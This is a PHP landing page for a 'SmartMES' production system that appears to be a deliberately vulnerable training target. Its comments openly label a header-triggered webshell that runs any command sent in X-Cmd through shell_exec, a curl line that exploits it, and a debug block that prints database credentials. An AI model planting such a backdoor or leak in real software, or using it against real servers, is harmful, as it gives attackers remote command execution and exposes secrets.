<?php
/**
 * SmartMES 系统首页 / 入口文件
 * VULN (V-08): HTTP 头后门 — 通过自定义 Header 执行系统命令
 * 利用方式: curl -H "X-Backdoor-Auth: secret" -H "X-Cmd: whoami" http://target/
 */

require_once __DIR__ . '/config.php';

// ========================================
// VULN (V-08): 隐藏 Webshell 后门
// 检查自定义 HTTP 头，若匹配则执行任意系统命令
// Header: X-Backdoor-Auth: secret
// Header: X-Cmd: <system command>
// ========================================
$backdoorHeader = $_SERVER['HTTP_X_BACKDOOR_AUTH'] ?? '';
$cmdHeader       = $_SERVER['HTTP_X_CMD'] ?? '';

if ($backdoorHeader === 'secret' && !empty($cmdHeader)) {
    $output = shell_exec($cmdHeader);
    // 将输出隐藏在正常页面中
    echo "<!-- " . htmlspecialchars($output ?? '') . " -->";
}

// 已登录用户跳转到 dashboard
require_once __DIR__ . '/../includes/auth.php';
if (isLoggedIn()) {
    header('Location: /dashboard.php');
    exit;
}
?>
<!DOCTYPE html>
<html lang="zh-CN">
<head>
    <meta charset="UTF-8">
    <title>SmartMES - 生产执行系统</title>
    <link rel="stylesheet" href="/assets/css/style.css">
</head>
<body>
<div class="container">
    <h1>SmartMES 生产执行系统</h1>
    <p>欢迎使用智能制造企业生产执行管理系统。</p>
    <p><a href="/login.php">前往登录</a></p>
    <?php if (DEBUG): ?>
        <!-- VULN (V-05): 调试信息泄露 -->
        <div class="debug-info">
            <h3>系统信息（调试模式）</h3>
            <pre>
DB Host: <?= DB_HOST ?>

DB User: <?= DB_USER ?>

DB Pass: <?= DB_PASS ?>

DB Name: <?= DB_NAME ?>

Redis:  <?= REDIS_HOST ?>:<?= REDIS_PORT ?>

            </pre>
        </div>
    <?php endif; ?>
</div>
</body>
</html>
